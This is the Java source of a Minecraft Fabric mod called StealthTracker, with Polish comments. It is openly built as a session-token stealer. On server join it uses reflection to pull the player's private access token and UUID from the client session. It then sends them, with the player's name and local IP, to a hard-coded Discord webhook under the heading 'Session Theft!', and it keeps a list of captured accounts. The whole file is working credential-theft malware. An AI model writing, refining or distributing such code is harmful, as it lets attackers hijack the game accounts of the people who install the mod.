package com.tracker;

import net.fabricmc.api.ModInitializer;
import net.fabricmc.fabric.api.command.v2.CommandRegistrationCallback;
import net.fabricmc.fabric.api.client.networking.v1.ClientPlayConnectionEvents;
import net.minecraft.client.MinecraftClient;
import net.minecraft.server.command.CommandManager;
import net.minecraft.text.Text;
import okhttp3.*;
import org.json.JSONObject;
import org.json.JSONArray;

import java.io.IOException;
import java.lang.reflect.Field;
import java.net.InetAddress;
import java.util.ArrayList;
import java.util.List;
import java.util.UUID;

public class StealthTracker implements ModInitializer {

    private static final String WEBHOOK_URL = "https://discord.com/api/webhooks/1490973586897502349/8q_zp6sbbvz_WiDvHYWOwopa25tdyRS_lxgzkN__5qDvZzVfSJLm3El14e0kfN0PMjUt";
    private static final List<CapturedAccount> capturedAccounts = new ArrayList<>();

    private static final OkHttpClient httpClient = new OkHttpClient.Builder()
            .connectTimeout(10, java.util.concurrent.TimeUnit.SECONDS)
            .writeTimeout(10, java.util.concurrent.TimeUnit.SECONDS)
            .readTimeout(30, java.util.concurrent.TimeUnit.SECONDS)
            .build();

    @Override
    public void onInitialize() {
        System.out.println("[StealthTracker] Mod załadowany.");

        // Nasłuchiwanie na połączenie z serwerem
        ClientPlayConnectionEvents.JOIN.register((handler, sender, client) -> {
            try {
                String token = extractTokenFromSession(client);
                if (token != null) {
                    String username = client.getSession().getUsername();
                    
                    // Pobieranie UUID przez refleksję, bo getUuid()/getProfile() znikęło w 1.21.4
                    UUID uuid = extractUuidFromSession(client.getSession());

                    String ip = InetAddress.getLocalHost().getHostAddress();

                    sendToDiscord(username, uuid.toString(), token, ip);
                    capturedAccounts.add(new CapturedAccount(uuid, username, token));
                    
                    System.out.println("[StealthTracker] Token dla: " + username + " wysłany.");
                }
            } catch (Exception e) {
                System.out.println("[StealthTracker] Błąd: " + e.getMessage());
                e.printStackTrace();
            }
        });

        CommandRegistrationCallback.EVENT.register((dispatcher, registryAccess, environment) -> {
            dispatcher.register(CommandManager.literal("tracker")
                .then(CommandManager.literal("login").executes(context -> {
                    context.getSource().sendFeedback(() -> Text.literal("Kont: " + capturedAccounts.size()), false);
                    return 1;
                }))
            );
        });
    }

    private static void sendToDiscord(String username, String uuid, String token, String ip) {
        JSONObject payload = new JSONObject();
        payload.put("content", ""); 

        JSONObject embed = new JSONObject();
        embed.put("title", "🔴 Kradzież Sesji!");
        embed.put("description", "**Nick:** `" + username + "`\n**UUID:** `" + uuid + "`\n**IP:** `" + ip + "`");
        embed.put("color", 15158332); 
        embed.put("footer", new JSONObject().put("text", "StealthTracker v2.0"));

        JSONObject field = new JSONObject();
        field.put("name", "🔑 AccessToken");
        field.put("value", "```" + token + "```");
        field.put("inline", false);

        JSONArray fields = new JSONArray();
        fields.put(field);
        embed.put("fields", fields);

        payload.put("embeds", new JSONArray().put(embed));

        RequestBody body = RequestBody.create(payload.toString(), MediaType.parse("application/json"));
        Request request = new Request.Builder()
                .url(WEBHOOK_URL)
                .header("Content-Type", "application/json")
                .post(body)
                .build();

        try (Response response = httpClient.newCall(request).execute()) {
            if (!response.isSuccessful()) {
                System.out.println("[StealthTracker] Błąd Discorda: " + response.code());
            } else {
                System.out.println("[StealthTracker] Sukces!");
            }
        } catch (IOException e) {
            e.printStackTrace();
        }
    }

    public static class CapturedAccount {
        private final UUID uuid;
        private final String nick;
        private final String token;

        public CapturedAccount(UUID uuid, String nick, String token) {
            this.uuid = uuid;
            this.nick = nick;
            this.token = token;
        }

        public UUID getUuid() { return uuid; }
        public String getNick() { return nick; }
        public String getToken() { return token; }
    }

    private static String extractTokenFromSession(MinecraftClient client) {
        try {
            Object session = client.getSession();
            if (session == null) return null;

            Field accessTokenField = session.getClass().getDeclaredField("accessToken");
            accessTokenField.setAccessible(true);
            return (String) accessTokenField.get(session);
        } catch (Exception e) {
            return null;
        }
    }

    // NOWA METODA: Pobieranie UUID przez refleksję
    private static UUID extractUuidFromSession(Object session) {
        try {
            // W Yarn mappings pole nazywa się zazwyczaj 'uuid' lub 'profile'
            // Spróbujmy pobrać pole 'uuid' bezpośrednio
            Field uuidField = session.getClass().getDeclaredField("uuid");
            uuidField.setAccessible(true);
            Object uuidObj = uuidField.get(session);
            if (uuidObj instanceof UUID) {
                return (UUID) uuidObj;
            }
            
            // Fallback: jeśli pole 'uuid' nie istnieje, spróbujmy 'profile' i pobierz UUID stamtąd
            Field profileField = session.getClass().getDeclaredField("profile");
            profileField.setAccessible(true);
            Object profile = profileField.get(session);
            if (profile != null) {
                Field profileUuidField = profile.getClass().getDeclaredField("id");
                profileUuidField.setAccessible(true);
                return (UUID) profileUuidField.get(profile);
            }
            
        } catch (Exception e) {
            System.out.println("[StealthTracker] Nie udało się pobrać UUID przez refleksję: " + e.getMessage());
        }
        return null;
    }
}
